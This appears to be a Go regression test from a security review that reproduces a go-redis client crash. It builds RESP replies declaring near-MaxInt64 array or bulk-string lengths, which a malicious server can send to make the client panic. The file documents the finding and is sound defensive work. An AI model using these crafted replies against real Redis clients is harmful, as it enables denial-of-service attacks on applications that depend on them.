package libsfuzz

// Deterministic reproducer for the CONFIRMED go-redis v9.22.0 finding: a
// malicious/compromised target Redis server can crash a real *redis.Client
// (the exact object internal/dynamic/redis.go and internal/rotation/redis.go
// construct) by declaring an extreme RESP array/bulk-string length in reply
// to an ACL command, with zero validation against how many bytes/elements
// the connection can actually supply.
//
// This is wrapped in recover() so `go test ./...` documents the finding
// without itself crashing. See redis-review-notes.md for the full writeup,
// including why FuzzRedisDeclaredCountNoPanic's own 90s live run did NOT
// organically rediscover this (a fuzzer-exploration-depth limitation, not
// evidence the bug is hard to trigger for a real attacker).
import (
	"fmt"
	"strconv"
	"strings"
	"testing"
)

func TestRedisClientPanicsOnExtremeDeclaredCount(t *testing.T) {
	cases := []struct {
		name     string
		typeByte byte
		count    int64
		wantMsg  string
	}{
		// readSlice (proto/reader.go): "*<n>\r\n" -> make([]interface{}, n).
		// RespArray, RespSet('~'), and RespPush('>') all route through the
		// same readSlice call — array is the representative case.
		{"array declares near-MaxInt64 elements", '*', 1<<62 | 12345, "makeslice: len out of range"},
		// readStringReply (proto/reader.go): "$<n>\r\n" -> make([]byte, n+2).
		// Also reached by RespVerbatim('=') and RespBlobError('!').
		{"bulk string declares near-MaxInt64 bytes", '$', 1<<62 | 999, "makeslice: len out of range"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			resp := []byte{tc.typeByte}
			resp = append(resp, []byte(strconv.FormatInt(tc.count, 10))...)
			resp = append(resp, '\r', '\n')

			panicked := false
			var panicVal interface{}
			func() {
				defer func() {
					if rec := recover(); rec != nil {
						panicked = true
						panicVal = rec
					}
				}()
				// Deliberately NOT using runOneDoRoundTrip here — that helper
				// recovers internally and reports via t.Errorf, which would
				// swallow the panic before this test could assert on it.
				// runOneDoRoundTripNoRecover issues the identical real-call
				// shape but lets a panic propagate to this recover(), so a
				// future upstream fix (that stops panicking) turns this RED
				// — a loud prompt to update the test — rather than silently
				// passing either way.
				runOneDoRoundTripNoRecover(t, resp)
			}()

			if !panicked {
				t.Fatalf("%s: expected a panic (bug may be fixed upstream — update this test), got none", tc.name)
			}
			msgStr := fmt.Sprintf("%v", panicVal)
			if !strings.Contains(msgStr, tc.wantMsg) {
				t.Fatalf("%s: panicked with %q, expected it to contain %q", tc.name, msgStr, tc.wantMsg)
			}
			t.Logf("CONFIRMED: %s -> panic: %v", tc.name, panicVal)
		})
	}
}
